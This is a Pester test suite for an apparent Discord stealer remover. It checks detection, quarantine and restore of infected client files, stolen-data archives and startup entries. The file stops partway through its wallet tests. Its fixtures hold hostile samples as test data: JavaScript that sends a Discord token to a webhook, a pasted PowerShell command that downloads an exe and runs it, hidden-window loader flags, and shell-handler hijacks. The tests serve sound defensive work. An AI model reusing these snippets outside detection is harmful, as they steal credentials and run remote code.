#Requires -Version 5.1

<#
    Sanity tests for MrBeastScamRemover.

    These never touch a real infection. The quarantine and restore paths run
    against made-up files in Pester's TestDrive folder.
#>

BeforeAll {
    $root       = Split-Path -Parent $PSScriptRoot
    $scriptPath = Join-Path $root 'src\MrBeast-Discord-Scam-Remover.ps1'
    $launcher   = Join-Path $root 'MrBeast-Discord-Scam-Remover.cmd'
    $readme     = Join-Path $root 'README.md'
    $docs       = Join-Path $root 'docs'

    $ast = [System.Management.Automation.Language.Parser]::ParseFile(
        $scriptPath,
        [ref]$null,
        [ref]$null
    )

    $content = Get-Content -LiteralPath $scriptPath -Raw

    # Dot-sourcing only defines the functions. The engine's entry point checks
    # the invocation name, so the scan does not start here.
    . $scriptPath

    $script:QuarantineRoot = Join-Path $TestDrive 'quarantine'
    $script:QuarantineDir  = Join-Path $script:QuarantineRoot 'run-test'
    $script:RunId          = 'run-test'

    function Test-VerifyNothing { }
    function Test-VerifyLeftover {
        Add-Finding -Rule 'LOADER-SCRIPT' -Severity High -Category File `
            -Title 'Leftover <script> & sample' -Target 'C:\Users\Test\AppData\Local\Temp\S836.ps1' `
            -Detail 'still there' -Removable -Action 'Quarantine' -ActionLabel 'move to quarantine'
    }
    function Test-VerifyManualHigh {
        Add-Finding -Rule 'C2-CONNECTION' -Severity High -Category Network `
            -Title 'High finding without an automatic fix' -Target '203.0.113.9:443' `
            -Detail 'state Established, process chrome'
    }
    function Test-VerifyBroken { throw 'boom' }
}

Describe 'MrBeastScamRemover engine' {

    It 'exists' {
        Test-Path -LiteralPath $scriptPath | Should -BeTrue
    }

    It 'parses without syntax errors' {
        $errors = $null
        [System.Management.Automation.Language.Parser]::ParseFile(
            $scriptPath,
            [ref]$null,
            [ref]$errors
        ) | Out-Null

        $errors.Count | Should -Be 0
    }

    It 'requires PowerShell 5.1' {
        (Get-Content -LiteralPath $scriptPath -TotalCount 1) | Should -Be '#Requires -Version 5.1'
    }

    It 'has no user-facing switches at all' {
        $ast.ParamBlock | Should -BeNullOrEmpty
        $content | Should -Not -Match '(?<![\w-])-(Remediate|WhatIf|Deep|ScanAllDrives|CleanTraces|Purge|BlockC2|UnblockC2|Restore|ReportPath|QuarantineDir|NoElevate|NoPause|Interactive|Yes|ExcludePath)\b'
    }

    It 'protects the analysis scratch files' {
        $content | Should -Match "Join-Path \`$env:TEMP 'opencode'"
        $content | Should -Match "Join-Path \`$env:TEMP 'tic\.txt'"
    }

    It 'never waits for input on a build runner' {
        $content | Should -Match '\$env:CI'
        $content | Should -Match '\$env:GITHUB_ACTIONS'
        $content | Should -Match 'IsCI'
    }

    It 'always runs the deep sweep' {
        @($script:ScanSteps | Where-Object { $_[0] -eq 'Test-DeepSweep' }).Count | Should -Be 1
        $content | Should -Not -Match 'if\s*\(\s*\$Deep\s*\)'
    }

    It 'contains the self-identification marker' {
        Select-String -LiteralPath $scriptPath -Pattern 'MrBeastScamRemover-Engine-Marker' -Quiet |
            Should -BeTrue
    }

    It 'contains every known hash from the analysis' {
        $content | Should -Match 'BF90FD5B423AF3520413B5D6683839D98445535D15045E9C8966C858B8060B12'
        $content | Should -Match '732CB4ED71E84810C4EFFC9AD84734B67AF0D590E217EDE06C710E7B79200F46'
        $content | Should -Match '17EE0D0015B14D44F2220E7C47F1198DF199F4A40C3CB62B9CE4803221505AB7'
        $content | Should -Match '98750C970207C7E1AB191DB617A13CEF6FE6685B94F241BDC20108F3B78280F6'
    }

    It 'has a quarantine folder per run and a restore prompt' {
        $content | Should -Match 'Join-Path \$script:QuarantineRoot \$script:RunId'
        $content | Should -Match 'Get-NewestQuarantineManifest'
        $content | Should -Match 'Delete this quarantine folder for good'
    }

    It 'does not contain the old remediation function' {
        $content | Should -Not -Match 'function Invoke-Remediation'
    }
}

Describe 'Detection helpers' {

    It 'scores a loader-shaped script as malicious' {
        $text = @'
ScriptBlock::Create
VirtualAlloc
CreateThread
DownloadData
AesManaged
FromBase64String
CloudTrust
GetConsoleWindow
ShowWindow
TR1991
powershell -w h -nop -ep bypass
'@

        $score = Get-LoaderScore -Text $text -Name 'S836.ps1' -Size 400KB
        $score.Strong | Should -BeTrue
        $score.Score | Should -BeGreaterThan 5
    }

    It 'scores a hidden PowerShell command as high risk' {
        $risk = Get-CommandRisk 'powershell.exe -w h -nop -ep bypass -File S836.ps1'
        $risk.Score | Should -BeGreaterThan 4
    }

    It 'leaves a normal program alone' {
        $risk = Get-CommandRisk 'C:\Windows\System32\notepad.exe'
        $risk.Score | Should -Be 0
    }
}

Describe 'Discord client check' {

    BeforeAll {
        function New-DiscordFixtureRoot {
            param(
                [string]$Index = 'module.exports = require("./core.asar");',
                [string]$ExtraName = '',
                [string]$ExtraText = ''
            )

            $root   = Join-Path $TestDrive ('discord-' + [guid]::NewGuid().ToString('N'))
            $folder = Join-Path $root 'app-1.0.0\modules\discord_desktop_core-1\discord_desktop_core'
            New-Item -ItemType Directory -Path $folder -Force | Out-Null
            Set-Content -LiteralPath (Join-Path $folder 'index.js') -Value $Index

            if ($ExtraName) {
                Set-Content -LiteralPath (Join-Path $folder $ExtraName) -Value $ExtraText
            }

            return $root
        }
    }

    BeforeEach {
        $script:Findings    = New-Object System.Collections.Generic.List[object]
        $script:Targets     = @{}
        $script:CheckBuffer = New-Object System.Collections.Generic.List[object]
        $script:CheckOpen   = $false
        $script:CheckName   = ''
        $script:CheckCount  = 0
        $script:SilentScan  = $true
    }

    It 'leaves a stock Discord client alone' {
        $root = New-DiscordFixtureRoot

        Test-DiscordClient -Roots @($root)

        $script:Findings.Count | Should -Be 0
    }

    It 'flags a system DLL name inside the client folder' {
        $root = New-DiscordFixtureRoot
        $dll  = Join-Path $root 'app-1.0.0\profapi.dll'
        Set-Content -LiteralPath $dll -Value 'MZ fake'

        Test-DiscordClient -Roots @($root)

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'DISCORD-DLL'
        $script:Findings[0].Severity | Should -Be 'High'
        $script:Findings[0].Tier | Should -Be 'Fix'
        $script:Findings[0].Action | Should -Be 'Quarantine'
        Test-Path -LiteralPath $dll | Should -BeTrue
    }

    It 'ignores a machine without Discord installed' {
        Test-DiscordClient -Roots @((Join-Path $TestDrive 'no-discord-here'))

        $script:Findings.Count | Should -Be 0
    }

    It 'asks before repairing a modified loader' {
        $root = New-DiscordFixtureRoot -Index 'console.log("hello");'

        Test-DiscordClient -Roots @($root)

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'DISCORD-MODIFIED'
        $script:Findings[0].Severity | Should -Be 'Medium'
        $script:Findings[0].Tier | Should -Be 'Review'
        $script:Findings[0].Action | Should -Be 'RepairDiscord'
        Test-Path -LiteralPath $script:Findings[0].Target | Should -BeTrue
    }

    It 'raises a token-stealing loader to High' {
        $index = @'
const token = localStorage.getItem("token");
fetch("https://discord.com/api/webhooks/1/abc", { method: "POST", body: token });
'@
        $root = New-DiscordFixtureRoot -Index $index

        Test-DiscordClient -Roots @($root)

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'DISCORD-INJECTED'
        $script:Findings[0].Severity | Should -Be 'High'
        $script:Findings[0].Tier | Should -Be 'Fix'
        $script:Findings[0].Action | Should -Be 'RepairDiscord'
        $script:Findings[0].Detail | Should -Match 'token'
        $script:Findings[0].Detail | Should -Match 'webhook'
    }

    It 'recognises a known client mod as information' {
        $index = 'module.exports = require("./core.asar"); require("C:\Users\Test\AppData\Roaming\BetterDiscord\data\betterdiscord.asar");'
        $root  = New-DiscordFixtureRoot -Index $index

        Test-DiscordClient -Roots @($root)

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'DISCORD-MOD'
        $script:Findings[0].Severity | Should -Be 'Info'
    }

    It 'flags an extra token-stealing script in the client folder' {
        $grabber = @'
const token = localStorage.getItem("token");
fetch("https://discord.com/api/webhooks/1/abc", { body: token });
'@
        $root = New-DiscordFixtureRoot -ExtraName 'grabber.js' -ExtraText $grabber

        Test-DiscordClient -Roots @($root)

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'DISCORD-EXTRA'
        $script:Findings[0].Severity | Should -Be 'High'
        $script:Findings[0].Target | Should -Match 'grabber\.js$'
    }

    It 'reports a harmless extra script as Medium' {
        $root = New-DiscordFixtureRoot -ExtraName 'helper.js' -ExtraText 'console.log("helper");'

        Test-DiscordClient -Roots @($root)

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'DISCORD-EXTRA'
        $script:Findings[0].Severity | Should -Be 'Medium'
    }
}

Describe 'Discord client in depth' {

    BeforeAll {
        function New-TestAsar {
            param([string]$Path, [hashtable]$Files, [string]$Damage = '')

            $latin = [Text.Encoding]::GetEncoding(28591)
            $sha = [Security.Cryptography.SHA256]::Create()
            $body = New-Object System.Collections.Generic.List[byte]
            $index = @()
            foreach ($name in @($Files.Keys | Sort-Object)) {
                $bytes = $latin.GetBytes([string]$Files[$name])
                $hash = ([BitConverter]::ToString($sha.ComputeHash($bytes)) -replace '-', '').ToLowerInvariant()
                $index += '"{0}":{{"size":{1},"offset":"{2}","integrity":{{"algorithm":"SHA256","hash":"{3}"}}}}' -f $name, $bytes.Length, $body.Count, $hash
                if ($name -eq $Damage) { $bytes[0] = $bytes[0] -bxor 1 }
                $body.AddRange([byte[]]$bytes)
            }
            $json = $latin.GetBytes('{"files":{' + ($index -join ',') + '}}')
            $pad = (4 - ($json.Length % 4)) % 4
            $all = New-Object System.Collections.Generic.List[byte]
            foreach ($number in @(4, ($json.Length + $pad + 8), ($json.Length + $pad + 4), $json.Length)) { $all.AddRange([BitConverter]::GetBytes([uint32]$number)) }
            $all.AddRange([byte[]]$json)
            for ($i = 0; $i -lt $pad; $i++) { $all.Add(0) }
            $all.AddRange($body)
            [IO.File]::WriteAllBytes($Path, $all.ToArray())
        }

        function New-ClientRoot {
            $root = Join-Path $TestDrive ('client-' + [guid]::NewGuid().ToString('N'))
            $core = Join-Path $root 'app-1.0.0\modules\discord_desktop_core-1\discord_desktop_core'
            $voice = Join-Path $root 'app-1.0.0\modules\discord_voice-1\discord_voice'
            $resources = Join-Path $root 'app-1.0.0\resources'
            New-Item -ItemType Directory -Path $core, $voice, $resources -Force | Out-Null
            Set-Content -LiteralPath (Join-Path $core 'index.js') -Value "module.exports = require('./core.asar');"
            Set-Content -LiteralPath (Join-Path $core 'package.json') -Value '{"name": "discord_desktop_core", "version": "0.0.0", "private": "true", "main": "index.js"}'
            Set-Content -LiteralPath (Join-Path $voice 'index.js') -Value "const child_process = require('child_process'); fetch('https://discord.com/x');"
            New-TestAsar -Path (Join-Path $core 'core.asar') -Files @{ 'bundle.js' = 'getToken(); // Vencord BetterDiscord dQw4w9WgXcQ'; 'package.json' = '{}' }
            New-TestAsar -Path (Join-Path $resources 'app.asar') -Files @{ 'bundle.js' = 'require("child_process")'; 'package.json' = '{"name":"discord"}' }
            return [pscustomobject]@{ Root = $root; Core = $core; Voice = $voice; Resources = $resources }
        }

        function Set-QuarantineRun {
            $script:QuarantineRoot = Join-Path $TestDrive ('q-' + [guid]::NewGuid().ToString('N'))
            $script:QuarantineDir = Join-Path $script:QuarantineRoot 'run'
        }
        $script:Grabber = "fetch('https://discord.com/api/webhooks/1360401843963826236/abc', {body: t})"
    }

    BeforeEach {
        $script:Findings    = New-Object System.Collections.Generic.List[object]
        $script:Actions     = New-Object System.Collections.Generic.List[object]
        $script:Targets     = @{}
        $script:CheckBuffer = New-Object System.Collections.Generic.List[object]
        $script:CheckOpen   = $false
        $script:SilentScan  = $true
        $script:SavedRoot = $script:QuarantineRoot
        $script:SavedDir = $script:QuarantineDir
    }

    AfterEach {
        $script:QuarantineRoot = $script:SavedRoot
        $script:QuarantineDir = $script:SavedDir
    }

    It 'leaves a complete stock client alone' {
        $client = New-ClientRoot
        # Small archives that name a mod count as a mod, so grow the core to a real size.
        New-TestAsar -Path (Join-Path $client.Core 'core.asar') -Files @{ 'bundle.js' = ('getToken(); // Vencord BetterDiscord dQw4w9WgXcQ ' + ('x' * 600KB)) }
        Test-DiscordClient -Roots @($client.Root)
        ($script:Findings | ForEach-Object { $_.Rule + ' ' + $_.Target }) | Should -BeNullOrEmpty
    }

    It 'reads the file list of an archive' {
        $file = Join-Path $TestDrive 'list.asar'
        New-TestAsar -Path $file -Files @{ 'a.js' = 'one'; 'b.js' = 'three' }
        $archive = Read-AsarArchive -Path $file
        $archive.Valid | Should -BeTrue
        @($archive.Entries | ForEach-Object { $_.Name }) | Should -Be @('a.js', 'b.js')
        (Get-AsarVerdict -Path $file).Kind | Should -Be 'stock'
    }

    It 'proves that an archive was changed with its own checksums' {
        $client = New-ClientRoot
        New-TestAsar -Path (Join-Path $client.Resources 'app.asar') -Files @{ 'bundle.js' = 'let a = 1'; 'package.json' = '{}' } -Damage 'bundle.js'
        New-TestAsar -Path (Join-Path $client.Core 'core.asar') -Files @{ 'bundle.js' = 'let b = 1' }
        Test-DiscordClient -Roots @($client.Root)
        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'DISCORD-ARCHIVE'
        $script:Findings[0].Tier | Should -Be 'Review'
        $script:Findings[0].Detail | Should -Match 'bundle\.js'
    }

    It 'finds stealer code inside <Name>' -TestCases @(
        @{ Name = 'app.asar'; Where = 'Resources' }
        @{ Name = 'core.asar'; Where = 'Core' }
    ) {
        param($Name, $Where)
        $client = New-ClientRoot
        $file = Join-Path $client.$Where $Name
        New-TestAsar -Path $file -Files @{ 'bundle.js' = ('let a = 1;' + $script:Grabber) }
        Test-DiscordClient -Roots @($client.Root)
        $hit = @($script:Findings | Where-Object { $_.Target -eq $file })
        $hit.Count | Should -Be 1
        $hit[0].Severity | Should -Be 'High'
        $hit[0].Tier | Should -Be 'Fix'
        $hit[0].Detail | Should -Match 'reinstall'
    }

    It 'does not call an unreadable or garbage archive a stealer' {
        $file = Join-Path $TestDrive 'bad.asar'
        Set-Content -LiteralPath $file -Value 'this is not an archive at all'
        $verdict = Get-AsarVerdict -Path $file
        $verdict.Kind | Should -Be 'modified'
        $verdict.High | Should -BeFalse
        (Get-AsarVerdict -Path (Join-Path $TestDrive 'missing.asar')).Kind | Should -Be 'stock'
    }

    It 'knows a client mod archive' {
        $file = Join-Path $TestDrive 'mod.asar'
        New-TestAsar -Path $file -Files @{ 'index.js' = 'require("C:\\Users\\me\\AppData\\Roaming\\Vencord\\dist\\patcher.js")' }
        (Get-AsarVerdict -Path $file).Kind | Should -Be 'mod'
    }

    It 'does not let a stealer hide behind the name of a mod' {
        $verdict = Get-DiscordClientVerdict -Text ("// BetterDiscord require`n" + $script:Grabber)
        $verdict.Kind | Should -Be 'suspicious'
        $verdict.High | Should -BeTrue
        (Get-DiscordClientVerdict -Text 'require("C:\\x\\betterdiscord.asar"); module.exports = require("./core.asar");').Kind | Should -Be 'mod'
    }

    It 'recognises what injected code does: <Why>' -TestCases @(
        @{ Text = 'if (url.includes("api.stripe.com/v1/tokens")) send(card)'; Why = 'cards' }
        @{ Text = 'const f = "wss://remote-auth-gateway.discord.gg/?v=2"'; Why = 'QR logins' }
        @{ Text = 'window.webpackChunkdiscord_app.push([[""],{},e=>{m=[];for(let c in e.c)m.push(e.c[c])}]),m.find(m=>m?.exports?.default?.getToken)'; Why = 'token' }
        @{ Text = 'case r.endsWith("/auth/login"): a(); case r.endsWith("/mfa/totp"): b();'; Why = 'logins' }
    ) {
        param($Text, $Why)
        (Get-DiscordClientVerdict -Text $Text).High | Should -BeTrue
    }

    It 'flags an oversized index.js even when the code is unreadable' {
        $client = New-ClientRoot
        Set-Content -LiteralPath (Join-Path $client.Core 'index.js') -Value ('var _0x1=' + ('9' * 120KB))
        Test-DiscordClient -Roots @($client.Root)
        $hit = @($script:Findings | Where-Object { $_.Rule -eq 'DISCORD-INJECTED' })
        $hit.Count | Should -Be 1
        $hit[0].Detail | Should -Match 'one line'
    }

    It 'finds the injection in another module' {
        $client = New-ClientRoot
        Add-Content -LiteralPath (Join-Path $client.Voice 'index.js') -Value $script:Grabber
        Test-DiscordClient -Roots @($client.Root)
        $hit = @($script:Findings | Where-Object { $_.Rule -eq 'DISCORD-MODULE' })
        $hit.Count | Should -Be 1
        $hit[0].Tier | Should -Be 'Fix'
        $hit[0].Detail | Should -Match 'discord_voice-1'
    }

    It 'removes the extra start folder and can put it back' {
        $client = New-ClientRoot
        $app = Join-Path $client.Resources 'app'
        New-Item -ItemType Directory -Path $app | Out-Null
        Set-Content -LiteralPath (Join-Path $app 'package.json') -Value '{"name":"discord","main":"start.js"}'
        Set-Content -LiteralPath (Join-Path $app 'start.js') -Value $script:Grabber
        Test-DiscordClient -Roots @($client.Root)
        $hit = @($script:Findings | Where-Object { $_.Rule -eq 'DISCORD-APP-FOLDER' })
        $hit.Count | Should -Be 1
        $hit[0].Tier | Should -Be 'Fix'
        $hit[0].Detail | Should -Match '^start\.js'

        Set-QuarantineRun
        (Invoke-Finding -Finding $hit[0]).Result | Should -Be 'quarantined'
        Test-Path -LiteralPath $app | Should -BeFalse
        Test-Path -LiteralPath (Join-Path $client.Resources 'app.asar') | Should -BeTrue
        Write-Manifest
        Invoke-Restore -ManifestPath (Join-Path $script:QuarantineDir 'manifest.csv')
        Get-Content -LiteralPath (Join-Path $app 'start.js') -Raw | Should -Match 'webhooks'
    }

    It 'asks about a start folder without stealer code' {
        $client = New-ClientRoot
        $app = Join-Path $client.Resources 'app'
        New-Item -ItemType Directory -Path $app | Out-Null
        Set-Content -LiteralPath (Join-Path $app 'index.js') -Value 'console.log(1)'
        Test-DiscordClient -Roots @($client.Root)
        @($script:Findings | Where-Object { $_.Rule -eq 'DISCORD-APP-FOLDER' })[0].Tier | Should -Be 'Review'
    }

    It 'repairs a changed start file and can undo it' {
        $client = New-ClientRoot
        $package = Join-Path $client.Core 'package.json'
        $bad = '{"name": "discord_desktop_core", "main": "inject.js", "private": "true"}'
        Set-Content -LiteralPath $package -Value $bad -NoNewline
        Test-DiscordClient -Roots @($client.Root)
        $hit = @($script:Findings | Where-Object { $_.Rule -eq 'DISCORD-PACKAGE' })
        $hit.Count | Should -Be 1

        Set-QuarantineRun
        (Invoke-Finding -Finding $hit[0]).Result | Should -Be 'repaired'
        (Get-Content -LiteralPath $package -Raw | ConvertFrom-Json).main | Should -Be 'index.js'
        (Get-Content -LiteralPath $package -Raw | ConvertFrom-Json).private | Should -Be 'true'
        Write-Manifest
        Invoke-Restore -ManifestPath (Join-Path $script:QuarantineDir 'manifest.csv')
        Get-Content -LiteralPath $package -Raw | Should -Be $bad
    }

    It 'flags unsigned programs and system DLL names, not other files' {
        $client = New-ClientRoot
        $app = Join-Path $client.Root 'app-1.0.0'
        Set-Content -LiteralPath (Join-Path $app 'version.dll') -Value 'MZ fake'
        Set-Content -LiteralPath (Join-Path $app 'Helper.exe') -Value 'MZ fake'
        Set-Content -LiteralPath (Join-Path $app 'notes.txt') -Value 'text'
        Test-DiscordClient -Roots @($client.Root)
        @($script:Findings | Where-Object { $_.Target -like '*version.dll' })[0].Rule | Should -Be 'DISCORD-DLL'
        $program = @($script:Findings | Where-Object { $_.Target -like '*Helper.exe' })[0]
        $program.Rule | Should -Be 'DISCORD-PROGRAM'
        $program.Tier | Should -Be 'Review'
        @($script:Findings | Where-Object { $_.Target -like '*notes.txt' }).Count | Should -Be 0
    }

    It 'removes a foreign update address and keeps valid settings: <Json>' -TestCases @(
        @{ Json = '{"UPDATE_ENDPOINT": "https://updates.example/x", "MINIMIZE_TO_TRAY": false}'; Left = 1 }
        @{ Json = '{"MINIMIZE_TO_TRAY": false, "UPDATE_ENDPOINT": "https://updates.example/x"}'; Left = 1 }
        @{ Json = '{"A": 1, "NEW_UPDATE_ENDPOINT": "https:\/\/updates.example\/x", "UPDATE_ENDPOINT": "https://updates.example/x", "B": 2}'; Left = 2 }
        @{ Json = '{"UPDATE_ENDPOINT": "https://updates.example/x"}'; Left = 0 }
    ) {
        param($Json, $Left)
        $file = Join-Path $TestDrive ('settings-' + [guid]::NewGuid().ToString('N') + '.json')
        Set-Content -LiteralPath $file -Value $Json -NoNewline
        Test-DiscordClient -Settings @($file)
        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'DISCORD-UPDATER'
        $script:Findings[0].Tier | Should -Be 'Review'
        Set-QuarantineRun
        (Invoke-Finding -Finding $script:Findings[0]).Result | Should -Be 'repaired'
        $after = Get-Content -LiteralPath $file -Raw
        $after | Should -Not -Match 'ENDPOINT'
        @(($after | ConvertFrom-Json).PSObject.Properties).Count | Should -Be $Left
    }

    It 'accepts the update address of Discord itself but not a look-alike' {
        @(Get-UpdateAddressOverride -Text '{"UPDATE_ENDPOINT":"https://updates.discord.com/"}').Count | Should -Be 0
        @(Get-UpdateAddressOverride -Text '{"MINIMIZE_TO_TRAY":true}').Count | Should -Be 0
        @(Get-UpdateAddressOverride -Text '{"UPDATE_ENDPOINT":"https://discord.com.example/"}').Count | Should -Be 1
    }
}

Describe 'Stolen data and stealer restarts' {

    BeforeAll {
        Add-Type -AssemblyName System.IO.Compression
        function New-LootZip {
            param([string]$Path, [string[]]$Names)
            $stream = [IO.File]::Create($Path)
            $zip = New-Object IO.Compression.ZipArchive($stream, [IO.Compression.ZipArchiveMode]::Create)
            foreach ($name in $Names) { [void]$zip.CreateEntry($name) }
            $zip.Dispose(); $stream.Dispose()
        }
        function New-PackedPython {
            param([string]$Path)
            [IO.File]::WriteAllBytes($Path, ([byte[]](0x4D, 0x5A) + (New-Object byte[] 5000) + [byte[]](0x4D, 0x45, 0x49, 12, 11, 10, 11, 14) + (New-Object byte[] 80)))
        }
    }

    BeforeEach {
        $script:Findings    = New-Object System.Collections.Generic.List[object]
        $script:Targets     = @{}
        $script:CheckBuffer = New-Object System.Collections.Generic.List[object]
        $script:CheckOpen   = $false
        $script:SilentScan  = $true
        $script:Case = Join-Path $TestDrive ('case-' + [guid]::NewGuid().ToString('N'))
        foreach ($name in @('temp', 'local', 'roaming', 'home')) { New-Item -ItemType Directory -Path (Join-Path $script:Case $name) -Force | Out-Null }
        $script:Places = @{ Temp = (Join-Path $script:Case 'temp'); LocalAppData = (Join-Path $script:Case 'local'); AppData = (Join-Path $script:Case 'roaming'); UserProfile = (Join-Path $script:Case 'home'); UserName = 'Alex' }
    }

    It 'finds the archive VVS Stealer names after the user' {
        New-LootZip -Path (Join-Path $script:Places.Temp 'Alex_vault.zip') -Names @('Chrome/passwords.txt')
        New-LootZip -Path (Join-Path $script:Places.Temp 'other_vault.zip') -Names @('readme.txt')
        $places = $script:Places
        Test-StolenData @places
        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'STOLEN-DATA'
        $script:Findings[0].Tier | Should -Be 'Fix'
        $script:Findings[0].Target | Should -Match 'Alex_vault\.zip$'
    }

    It 'finds a sorted collection of stolen data in a folder and in a zip' {
        $folder = Join-Path $script:Places.Temp 'x91\Chrome'
        New-Item -ItemType Directory -Path $folder -Force | Out-Null
        foreach ($name in @('Passwords.txt', 'Cookies.txt', 'Autofill.txt', 'Credit Cards.txt')) { Set-Content -LiteralPath (Join-Path $folder $name) -Value 'x' }
        New-LootZip -Path (Join-Path $script:Places.LocalAppData 'a1.zip') -Names @('all_passwords.txt', 'cookies.json', 'discord_tokens.txt', 'history.csv')
        $places = $script:Places
        Test-StolenData @places
        @($script:Findings | Where-Object { $_.Severity -eq 'High' }).Count | Should -Be 2
        @($script:Findings | Where-Object { $_.Target -match 'x91$' }).Count | Should -Be 1
    }

    It 'ignores ordinary files with similar names' {
        $folder = Join-Path $script:Places.Temp 'npm-cache'
        New-Item -ItemType Directory -Path $folder -Force | Out-Null
        foreach ($name in @('login.json', 'history.json', 'package.json', 'tokenizer.json', 'discards.json')) { Set-Content -LiteralPath (Join-Path $folder $name) -Value '{}' }
        New-LootZip -Path (Join-Path $script:Places.UserProfile 'homework.zip') -Names @('cookies.txt', 'recipe.txt')
        $places = $script:Places
        Test-StolenData @places
        $script:Findings.Count | Should -Be 0
    }

    It 'finds the work folders of known stealers' {
        New-Item -ItemType Directory -Path (Join-Path $script:Places.LocalAppData 'nyx-local'), (Join-Path $script:Places.Temp 'MicrosoftServicingDevicingService') | Out-Null
        $places = $script:Places
        Test-StolenData @places
        @($script:Findings | Where-Object { $_.Rule -eq 'STEALER-LEFTOVER' -and $_.Tier -eq 'Fix' }).Count | Should -Be 2
    }

    It 'finds the files AmcaStealer, Skuld and Powercat leave behind' {
        $places = $script:Places
        New-Item -ItemType Directory -Path (Join-Path $places.Temp 'WinSysSvc\resources\pypython'), (Join-Path $places.LocalAppData 'ServiceHelper'),
            (Join-Path $places.AppData 'Microsoft\Protect') -Force | Out-Null
        foreach ($file in @((Join-Path $places.Temp 'abe_worker_4312.py'), (Join-Path $places.LocalAppData 'ServiceHelper\runsys.vbs'),
                (Join-Path $places.AppData 'Microsoft\Protect\SecurityHealthSystray.exe'), (Join-Path $places.UserProfile 'SquirrelInteractive.bin'))) { Set-Content -LiteralPath $file -Value 'x' }
        Test-StolenData @places
        $hits = @($script:Findings | Where-Object { $_.Rule -eq 'STEALER-LEFTOVER' })
        $hits.Count | Should -Be 5
        @($hits | Where-Object { $_.Tier -ne 'Fix' }).Count | Should -Be 0
    }

    It 'does not judge a folder by its name alone' {
        $places = $script:Places
        foreach ($name in @('ServiceHelper', 'HostService')) {
            New-Item -ItemType Directory -Path (Join-Path $places.LocalAppData $name) | Out-Null
            Set-Content -LiteralPath (Join-Path $places.LocalAppData ($name + '\settings.json')) -Value '{}'
        }
        New-Item -ItemType Directory -Path (Join-Path $places.Temp 'WinSysSvc') | Out-Null
        Test-StolenData @places
        $script:Findings.Count | Should -Be 0
    }

    It 'asks about a packed Python program at startup, and is sure once Discord is injected' {
        $startup = Join-Path $script:Case 'startup'
        New-Item -ItemType Directory -Path $startup | Out-Null
        $file = Join-Path $startup 'updater.exe'
        New-PackedPython -Path $file
        Test-IsPackedPython $file | Should -BeTrue

        Test-StartupFolders -Folders @($startup)
        $script:Findings[0].Rule | Should -Be 'STARTUP-EXE'
        $script:Findings[0].Tier | Should -Be 'Review'
        $script:Findings[0].Detail | Should -Match 'Python'

        $script:Findings.Clear(); $script:Targets = @{}
        Add-Finding -Rule 'DISCORD-INJECTED' -Severity High -Category Discord -Title 'x' -Target 'C:\x\index.js'
        Test-StartupFolders -Folders @($startup)
        $script:Findings[1].Rule | Should -Be 'STARTUP-STEALER'
        $script:Findings[1].Tier | Should -Be 'Fix'
    }

    It 'does not call every unsigned program a packed Python program' {
        $file = Join-Path $script:Case 'tool.exe'
        Set-Content -LiteralPath $file -Value ('MZ' + ('a' * 9000))
        Test-IsPackedPython $file | Should -BeFalse
        Test-IsPackedPython (Join-Path $script:Case 'missing.exe') | Should -BeFalse
    }

    It 'removes redirected Windows programs and keeps the normal ones' {
        $key = 'HKCU:\Software\MrBeastScamRemoverTest-' + [guid]::NewGuid().ToString('N')
        try {
            foreach ($entry in @(@('ms-settings\shell\open\command', 'C:\Users\Test\AppData\Roaming\a.exe'), @('exefile\shell\open\command', '"%1" %*'))) {
                New-Item -Path ($key + '\' + $entry[0]) -Force | Out-Null
                Set-Item -LiteralPath ($key + '\' + $entry[0]) -Value $entry[1]
            }
            New-ItemProperty -LiteralPath $key -Name 'windir' -Value 'cmd /c start a.exe &' | Out-Null
            Test-ShellHandlers -Classes $key -Environment $key
            @($script:Findings | ForEach-Object { $_.Rule }) | Should -Be @('SHELL-HANDLER', 'WINDIR-OVERRIDE')
            @($script:Findings | ForEach-Object { $_.Tier }) | Should -Be @('Fix', 'Fix')
            foreach ($finding in $script:Findings) { (Invoke-Finding -Finding $finding).Result | Should -Be 'removed' }
            Test-Path -LiteralPath ($key + '\ms-settings\shell\open') | Should -BeFalse
            Test-Path -LiteralPath ($key + '\exefile\shell\open\command') | Should -BeTrue
            (Get-Item -LiteralPath $key).GetValueNames() | Should -Not -Contain 'windir'
        } finally { Remove-Item -LiteralPath $key -Recurse -Force -ErrorAction SilentlyContinue }
    }

    It 'recognises the pasted command that delivers NyxStealer' {
        $verdict = Get-ClickFixVerdict -Text 'powershell -w h -ep bypass -c "Start-BitsTransfer -Source https://shop.example/vendor/jquery/img.png -Destination $env:USERPROFILE\Pictures\a.exe; Start-Process $env:USERPROFILE\Pictures\a.exe"'
        $verdict.Match | Should -BeTrue
        (Get-ClickFixVerdict -Text 'Start-BitsTransfer -Source https://download.example/file.iso -Destination D:\file.iso').Match | Should -BeFalse
    }
}

Describe 'Crypto wallet programs' {

    BeforeAll {
        $script:StockLicence = "Copyright (c) Electron contributors`nPermission is hereby granted, free of charge, to any person obtaining a copy`nhttps://example.org/licence"

        function New-WalletArchive {
            param([string]$Path, [string]$Code)
            $latin = [Text.Encoding]::GetEncoding(28591)
            $json = $latin.GetBytes('{"files":{"main.js":{"size":' + $Code.Length + ',"offset":"0"}}}')
            $all = New-Object System.Collections.Generic.List[byte]
            foreach ($number in @(4, ($json.Length + 8), ($json.Length + 4), $json.Length)) { $all.AddRange([BitConverter]::GetBytes([uint32]$number)) }
            $all.AddRange([byte[]]$json)
            $all.AddRange([byte[]]$latin.GetBytes($Code))
            [IO.File]::WriteAllBytes($Path, $all.ToArray())
        }

        # The smallest file with a resource section, which is all that is read.
        function New-WalletProgram {
            param([string]$Path, [string]$Hash = '')
            $bytes = New-Object byte[] 8192
            $put = { param($at, $data) [Array]::Copy([byte[]]$data, 0, $bytes, $at, $data.Length) }
            & $put 0 ([byte[]](0x4D, 0x5A))
            & $put 0x3C ([BitConverter]::GetBytes([int]0x80))
            & $put 0x86 ([BitConverter]::GetBytes([uint16]2))
